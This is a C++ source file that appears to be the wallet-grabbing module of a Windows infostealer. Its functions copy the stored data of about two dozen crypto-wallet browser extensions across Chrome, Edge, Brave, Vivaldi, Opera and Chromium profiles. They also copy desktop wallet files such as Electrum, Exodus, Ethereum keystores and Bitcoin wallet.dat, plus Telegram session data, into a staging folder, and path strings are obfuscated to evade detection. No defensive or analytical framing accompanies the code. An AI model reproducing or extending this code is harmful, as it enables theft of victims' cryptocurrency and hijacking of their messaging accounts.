#include "wallets.h"
#include "file_utils.h"
#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>

static size_t copy_dir_recursive(const std::wstring& src,
                                 const std::wstring& dst) {
    CreateDirectoryW(dst.c_str(), nullptr);
    WIN32_FIND_DATAW fd;
    HANDLE hFind = FindFirstFileW((src + L"\\*").c_str(), &fd);
    if (hFind == INVALID_HANDLE_VALUE) return 0;
    size_t copied = 0;
    do {
        if (wcscmp(fd.cFileName, L".") == 0 || wcscmp(fd.cFileName, L"..") == 0) continue;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) continue;
        std::wstring srcFile = src + L"\\" + fd.cFileName;
        std::wstring dstFile = dst + L"\\" + fd.cFileName;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            copied += copy_dir_recursive(srcFile, dstFile);
        } else if (CopyFileW(srcFile.c_str(), dstFile.c_str(), FALSE)) {
            ++copied;
        }
    } while (FindNextFileW(hFind, &fd));
    FindClose(hFind);
    return copied;
}

size_t grab_wallets(const std::wstring& outDir) {
    ensure_directory(outDir + XOBFW(L"\\wallets"));
    wchar_t appdata[MAX_PATH] = {};
    wchar_t local[MAX_PATH] = {};
    if (FAILED(SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0,
                                appdata)) ||
        FAILED(SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0,
                                local))) {
        return 0;
    }
    std::wstring A = appdata, L = local;
    size_t copied = 0;

    std::vector<std::wstring> extIds = {
        L"nkbihfbeogaeaoehlefnkodbefgpgknn", L"bfnaelmomeimhlpmgjnjophhpkkoljpa",
        L"fhbohimaelbohpjbbldcngcnapndodjp", L"hnfanknocfeofbddgcijnmhnfnkdnaad",
        L"egjidjbpglichdcondbcbdnbeeppgdph", L"jiidiaalihmmhddjgbnbgdfflelocpak",
        L"acmacodkjbdgmoleebolmdjonilkdbch", L"aholpfdialjgjfhomihkjbmgjidlcdno",
        L"dmkamcknogkgcdfhhbddcghachkejeap", L"ejbalbakoplchlghecdalmeeeajnimhm"
        , L"pdadjkfkgcafgbceimcpbkalnfnepbnm", L"aeachknmefphepccionboohckonoeemg",
        L"lpfcbjknijpeeillifnkikgncikgfhie", L"jngolmmfmgnjkhclgkbeifdkbcdfjehg",
        L"kpfopkelmapcoipemfendmdcghnegimn", L"mcohilncbfahbmmocfclnghaaodajfdc",
        L"ophjlpahpchlmihnnnihgmmeilfjmjjc", L"dhgnhgmnhidgcblcbihcekdchlnakpnd",
        L"dlcobpjiigpikoobohmabehhmhfoodbb", L"ibnejdfjmmkpcnlpebklmnkoeoihofec",
        L"hpglfhgfnhbgpjdenjgmdgoeiappafln", L"ilgcnhbhclhhmmonjhmnflapdkjdgjdo",
        L"lgmpcpglpngdoalbgeoldeajfclnhafa", L"cnmamaachppnkjgnildpdmkaakejnhae",
        L"fldemhehcmjncboipfdcoamjkjepjjhl", L"anmjkmnjielpfkednhcaijpkbmmpkfhn"
    };
    struct BrowserBase {
        std::wstring name;
        std::wstring path;
    };
    std::vector<BrowserBase> bases = {
        {L"Chrome", A + XOBFW(L"\\Google\\Chrome\\User Data")},
        {L"Chrome", L + XOBFW(L"\\Google\\Chrome\\User Data")},
        {L"Edge", A + XOBFW(L"\\Microsoft\\Edge\\User Data")},
        {L"Edge", L + XOBFW(L"\\Microsoft\\Edge\\User Data")},
        {L"Brave", A + XOBFW(L"\\BraveSoftware\\Brave-Browser\\User Data")},
        {L"Brave", L + XOBFW(L"\\BraveSoftware\\Brave-Browser\\User Data")},
        {L"Vivaldi", A + XOBFW(L"\\Vivaldi\\User Data")},
        {L"Vivaldi", L + XOBFW(L"\\Vivaldi\\User Data")},
        {L"Chromium", A + XOBFW(L"\\Chromium\\User Data")},
        {L"Opera", A + L"\\Opera Software\\Opera Stable"},
        {L"Opera GX", A + L"\\Opera Software\\Opera GX Stable"}
    };
    for (auto& browser : bases) {
        const std::wstring& base = browser.path;
        if (GetFileAttributesW(base.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        WIN32_FIND_DATAW fd;
        HANDLE hFind = FindFirstFileW((base + L"\\*").c_str(), &fd);
        if (hFind == INVALID_HANDLE_VALUE) continue;
        do {
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
            std::wstring pn = fd.cFileName;
            if (pn != L"Default" && pn.find(L"Profile") == std::wstring::npos) continue;
            std::wstring les = base + L"\\" + pn + L"\\Local Extension Settings";
            for (auto& id : extIds) {
                std::wstring src = les + L"\\" + id;
                if (GetFileAttributesW(src.c_str()) != INVALID_FILE_ATTRIBUTES) {
                    copied += copy_dir_recursive(
                        src, outDir + XOBFW(L"\\wallets\\")+ browser.name + L"\\" +
                             pn + L"\\" + id + L"\\local_extension");
                }
                std::wstring indexed =
                    base + L"\\" + pn + L"\\IndexedDB\\chrome-extension_" +
                    id + L"_0.indexeddb.leveldb";
                if (GetFileAttributesW(indexed.c_str()) != INVALID_FILE_ATTRIBUTES) {
                    copied += copy_dir_recursive(
                        indexed, outDir + XOBFW(L"\\wallets\\")+ browser.name + L"\\" +
                                 pn + L"\\" + id + L"\\indexeddb");
                }
            }
        } while (FindNextFileW(hFind, &fd));
        FindClose(hFind);
    }

    struct DesktopWallet {
        std::wstring source;
        std::wstring destination;
    };
    std::vector<DesktopWallet> desktop = {
        {A + XOBFW(L"\\Electrum\\wallets"), XOBFW(L"wallets\\desktop\\Electrum")},
        {A + L"\\Ethereum\\keystore", XOBFW(L"wallets\\desktop\\Ethereum")},
        {A + L"\\Exodus\\exodus.wallet", XOBFW(L"wallets\\desktop\\Exodus\\exodus.wallet")},
        {A + L"\\Atomic", XOBFW(L"wallets\\desktop\\Atomic")},
        {A + L"\\Coinomi", XOBFW(L"wallets\\desktop\\Coinomi")},
        {A + L"\\Guarda", XOBFW(L"wallets\\desktop\\Guarda")},
        {A + L"\\Trust Wallet", XOBFW(L"wallets\\desktop\\TrustWallet")},
        {A + L"\\Ledger Live", XOBFW(L"wallets\\desktop\\LedgerLive")},
        {A + L"\\Trezor Suite", XOBFW(L"wallets\\desktop\\TrezorSuite")},
        {L + XOBFW(L"\\Bitcoin\\wallets"), XOBFW(L"wallets\\desktop\\Bitcoin\\wallets")}
    };
    for (const auto& wallet : desktop) {
        const DWORD attributes =
            GetFileAttributesW(wallet.source.c_str());
        if (attributes == INVALID_FILE_ATTRIBUTES) continue;
        const std::wstring destination =
            outDir + L"\\" + wallet.destination;
        if (attributes & FILE_ATTRIBUTE_DIRECTORY) {
            copied += copy_dir_recursive(wallet.source, destination);
        } else if (copy_file_if_exists(wallet.source, destination)) {
            ++copied;
        }
    }

    const std::wstring bitcoinWallet =
        L + L"\\Bitcoin\\wallet.dat";
    if (GetFileAttributesW(bitcoinWallet.c_str()) != INVALID_FILE_ATTRIBUTES) {
        CreateDirectoryW((outDir + XOBFW(L"\\wallets\\desktop\\Bitcoin")).c_str(),
                         nullptr);
        if (CopyFileW(
                bitcoinWallet.c_str(),
                (outDir + XOBFW(L"\\wallets\\desktop\\Bitcoin\\wallet.dat")).c_str(),
                FALSE)) {
            ++copied;
        }
    }
    return copied;
}

size_t grab_misc(const std::wstring& outDir) {
    wchar_t appdata[MAX_PATH] = {};
    if (FAILED(SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0,
                                appdata))) {
        return 0;
    }
    std::wstring A = appdata;

    std::wstring tg = A + L"\\Telegram Desktop\\tdata";
    if (GetFileAttributesW(tg.c_str()) != INVALID_FILE_ATTRIBUTES) {
        return copy_dir_recursive(tg, outDir + L"\\telegram_tdata");
    }
    return 0;
}
